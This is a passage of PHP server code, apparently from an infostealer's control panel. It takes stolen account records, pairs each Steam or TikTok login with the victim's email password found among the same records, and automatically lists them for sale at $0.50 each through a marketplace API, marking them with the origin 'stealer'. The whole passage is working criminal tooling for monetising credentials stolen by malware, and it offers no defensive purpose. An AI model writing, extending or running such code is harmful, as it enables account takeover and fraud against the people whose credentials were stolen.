            $failCount++;
            $reason = "Missing LZT API key for auth: " . ($auth ?: 'empty');
            $failureReasons[$reason] = ($failureReasons[$reason] ?? 0) + 1;
            continue;
        }

        // 1. Steam Fast-Sell Integration
        if ($isSteam) {
            $email = strtolower(trim($username));
            $tokenHash = md5(strtolower(trim($website)) . '|' . $email . '|' . $password);

            if (isset($lztUploadedMap[$tokenHash])) {
                $skipCount++;
                continue;
            }

            $parts = explode('@', $email);
            $domain = end($parts);

            $providerWebsite = match ($domain) {
                'gmail.com' => 'accounts.google.com',
                default => $domain
            };

            $emailPassword = '';
            foreach ($accounts as $innerAccount) {
                if (!is_array($innerAccount)) {
                    continue;
                }

                $innerWebsite = $innerAccount['website'] ?? '';
                $innerUsername = $innerAccount['username'] ?? '';
                $innerPassword = $innerAccount['password'] ?? '';

                if (
                    is_string($innerUsername) &&
                    strtolower(trim($innerUsername)) === $email &&
                    is_string($innerWebsite) &&
                    (stripos($innerWebsite, $domain) !== false || stripos($innerWebsite, $providerWebsite) !== false) &&
                    stripos($innerWebsite, 'steam') === false
                ) {
                    $emailPassword = is_string($innerPassword) ? $innerPassword : '';
                    break;
                }
            }

            $accountData = [
                'auto_generate_title' => true,
                'price' => 0.50,
                'category_id' => 1,
                'currency' => 'usd',
                'item_origin' => 'stealer',
                'guarantee_duration' => 43200,
                'allow_ask_discount' => false,
                'email_type' => 'none',
                'login' => $email,
                'password' => is_string($password) ? $password : '',
                'has_email_login_data' => true,
                'email_login_data' => $email . ':' . $emailPassword,
            ];

            $lztResponse = lztFastSell($lztApiKey, $accountData);

            $lztItemId = null;
            if (!empty($lztResponse['response']['item']['item_id'])) {
                $lztItemId = strval($lztResponse['response']['item']['item_id']);
                $listedCount++;
                misc\mysql\query(
                    "INSERT INTO `lzt_tokens_history` (`token_hash`, `created_at`, `lzt_item_id`) VALUES (?, ?, ?)",
                    [$tokenHash, time(), $lztItemId]
                );
                $lztUploadedMap[$tokenHash] = true;
            } else {
                $failCount++;
                $respBody = $lztResponse['response'] ?? [];
                $errorMsg = is_array($respBody) ? ($respBody['error'] ?? $respBody['message'] ?? json_encode($respBody)) : (string)$respBody;
                if (empty($errorMsg)) {
                    $errorMsg = "HTTP Status: " . ($lztResponse['http_status'] ?? 'unknown');
                }
                $failureReasons[$errorMsg] = ($failureReasons[$errorMsg] ?? 0) + 1;
            }
        }

        // 2. TikTok Fast-Sell Integration
        if ($isTiktok) {
            $loginVal = $username;
            $tokenHash = md5(strtolower(trim($website)) . '|' . strtolower(trim($loginVal)) . '|' . $password);

            if (isset($lztUploadedMap[$tokenHash])) {
                $skipCount++;
                continue;
            }

            $emailPassword = '';
            if (is_string($username) && filter_var($username, FILTER_VALIDATE_EMAIL)) {
                $email = strtolower(trim($username));
                $parts = explode('@', $email);
                $domain = end($parts);

                $providerWebsite = match ($domain) {
                    'gmail.com' => 'accounts.google.com',
                    default => $domain
                };

                foreach ($accounts as $innerAccount) {
                    if (!is_array($innerAccount)) {
                        continue;
                    }

                    $innerWebsite = $innerAccount['website'] ?? '';
                    $innerUsername = $innerAccount['username'] ?? '';
                    $innerPassword = $innerAccount['password'] ?? '';

                    if (
                        is_string($innerUsername) &&
                        strtolower(trim($innerUsername)) === $email &&
                        is_string($innerWebsite) &&
                        (stripos($innerWebsite, $domain) !== false || stripos($innerWebsite, $providerWebsite) !== false) &&
                        stripos($innerWebsite, 'tiktok') === false
                    ) {
                        $emailPassword = is_string($innerPassword) ? $innerPassword : '';
                        break;
                    }
                }
            }

            $accountData = [
                'auto_generate_title' => true,
                'price' => 0.50,
                'category_id' => 20,
                'currency' => 'usd',
                'item_origin' => 'stealer',
                'guarantee_duration' => 43200,
                'allow_ask_discount' => false,
                'email_type' => 'none',
                'login' => $loginVal,
                'password' => is_string($password) ? $password : '',
                'has_email_login_data' => !empty($emailPassword),
                'email_login_data' => !empty($emailPassword) ? $loginVal . ':' . $emailPassword : '',
            ];

            $lztResponse = lztFastSell($lztApiKey, $accountData);

            $lztItemId = null;
            if (!empty($lztResponse['response']['item']['item_id'])) {
                $lztItemId = strval($lztResponse['response']['item']['item_id']);
                $listedCount++;
                misc\mysql\query(
                    "INSERT INTO `lzt_tokens_history` (`token_hash`, `created_at`, `lzt_item_id`) VALUES (?, ?, ?)",
                    [$tokenHash, time(), $lztItemId]
                );
                $lztUploadedMap[$tokenHash] = true;
            } else {
                $failCount++;
                $respBody = $lztResponse['response'] ?? [];
                $errorMsg = is_array($respBody) ? ($respBody['error'] ?? $respBody['message'] ?? json_encode($respBody)) : (string)$respBody;
                if (empty($errorMsg)) {
                    $errorMsg = "HTTP Status: " . ($lztResponse['http_status'] ?? 'unknown');
                }
                $failureReasons[$errorMsg] = ($failureReasons[$errorMsg] ?? 0) + 1;
            }
        }
    }

    die(json_encode([
        "success" => true,
        "message" => "Database accounts processed",
        "total_accounts_in_db" => count($accounts),
        "processed_valid_accounts" => $processedCount,
        "listed" => $listedCount,
        "skipped" => $skipCount,
        "failed" => $failCount,
        "failure_reasons" => $failureReasons
    ]));
    break;
default:
        die(json_encode(array(
            "success" => false,
            "message" => "Invalid Type"
        )));
}

$conn->close();
?>